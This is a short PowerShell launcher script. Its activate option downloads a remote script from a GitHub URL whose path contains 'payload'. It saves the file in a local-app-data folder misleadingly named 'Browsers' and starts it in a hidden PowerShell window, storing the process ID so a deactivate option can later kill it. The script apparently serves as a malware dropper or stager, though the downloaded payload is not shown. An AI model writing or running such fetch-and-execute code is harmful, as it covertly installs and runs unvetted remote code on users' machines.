
$global:sys_bsp = "https://raw.githubusercontent.com/IzanamiiDevv/kvtzye/refs/heads/main/payload/sys-bsp.ps1"
$global:PidDirectory = Join-Path $env:LOCALAPPDATA "Browsers"
$global:PidFile = Join-Path $global:PidDirectory "pid.txt"
$global:ScriptPath = Join-Path $global:PidDirectory "sys-bsp.ps1"

if (!(Test-Path $global:PidDirectory)) {
    New-Item -ItemType Directory -Path $global:PidDirectory -Force |
        Out-Null
}

function Clear-PidFile {
    if (Test-Path $global:PidFile) {
        Remove-Item $global:PidFile -Force
    }
}

function Activate {

    if (Test-Path $global:PidFile) {
        $storedPid = (Get-Content $global:PidFile -Raw).Trim()

        if (-not [string]::IsNullOrWhiteSpace($storedPid)) {
            Write-Host "PID file already contains data. Ignoring activation."
            return
        }
    }
    Clear-PidFile
    
    Invoke-WebRequest -Uri $global:sys_bsp -OutFile $global:ScriptPath

    $process = Start-Process `
    -FilePath "powershell.exe" `
    -ArgumentList "-NoProfile -ExecutionPolicy RemoteSigned -File `"$global:ScriptPath`"" `
    -WindowStyle Hidden `
    -PassThru

    Set-Content -Path $global:PidFile `
        -Value $process.Id -NoNewline

    Write-Host "sys-bsp started. PID: $($process.Id)"
}

function Deactivate {

    if (!(Test-Path $global:PidFile)) {
        Write-Host "No stored PID."
        return
    }

    try {
        $targetPid = [int](Get-Content $global:PidFile -Raw)

        $process = Get-Process -Id $targetPid `
            -ErrorAction SilentlyContinue

        if ($process -and $process.ProcessName -eq "powershell") {
            Stop-Process -Id $targetPid -Force
            Write-Host "sys-bsp terminated."
        }
        else {
            Write-Host "Process not found."
        }
    }
    finally {
        Clear-PidFile
    }
}

switch ($args[0]) {

    "--activate" {
        Activate
    }

    "--deactivate" {
        Deactivate
    }

    default {
        Write-Host "Usage:"
        Write-Host ".\launcher.ps1 --activate"
        Write-Host ".\launcher.ps1 --deactivate"
    }
}
